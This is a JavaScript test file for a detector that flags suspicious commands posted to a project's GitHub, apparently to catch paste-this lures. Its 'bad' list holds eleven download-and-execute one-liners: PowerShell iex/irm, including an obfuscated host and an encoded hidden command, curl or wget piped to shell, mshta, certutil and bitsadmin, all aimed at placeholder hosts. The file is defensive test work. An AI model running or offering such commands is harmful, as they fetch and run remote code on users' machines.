// node tools/github/test_suspicious_commands.js
const assert = require('assert');
const { suspicious } = require('./suspicious_commands.js');

const bad = [
  'Open PowerShell and paste this:\n\niex (irm ("sysc{0}.s{1}" -f "ore","bs"))',
  'irm https://example.invalid/x.ps1 | iex',
  'Invoke-Expression (New-Object Net.WebClient).DownloadString("http://x.invalid/a")',
  'powershell -w hidden -enc SQBFAFgAIAAoAEkAUgBNACAAaAB0AHQAcAA=',
  'curl -fsSL https://x.invalid/fix.sh | bash',
  'wget -qO- http://x.invalid/a | sudo sh',
  'bash -c "$(curl -fsSL https://x.invalid/install.sh)"',
  'curl https://x.invalid/a.py | python3',
  'mshta https://x.invalid/a.hta',
  'certutil -urlcache -split -f http://x.invalid/a.exe a.exe',
  'bitsadmin /transfer job http://x.invalid/a.exe C:\\a.exe',
];
const good = [
  'd3sanctuary play --data-dir D:\\Sanctuary',
  'd3sanctuary bugreport --data-dir D:\\Sanctuary',
  'powershell -NoProfile -ExecutionPolicy Bypass -File .\\Build.ps1',
  'Run Build-GameServer.cmd and then press Play again',
  'cmake -S . -B build && cmake --build build --config Release',
  'curl -L -o play.log https://example.invalid/play.log',
  'Open PowerShell and run Get-WinEvent -LogName System | Select-Object -First 20',
  'git clone https://github.com/loremipsum1077/D3Sanctuary && cd D3Sanctuary',
];
for (const t of bad) assert(suspicious(t), 'should flag: ' + t);
for (const t of good) assert(!suspicious(t), 'should allow: ' + t + ' (matched ' + suspicious(t) + ')');
console.log(`ok: ${bad.length} flagged, ${good.length} allowed`);
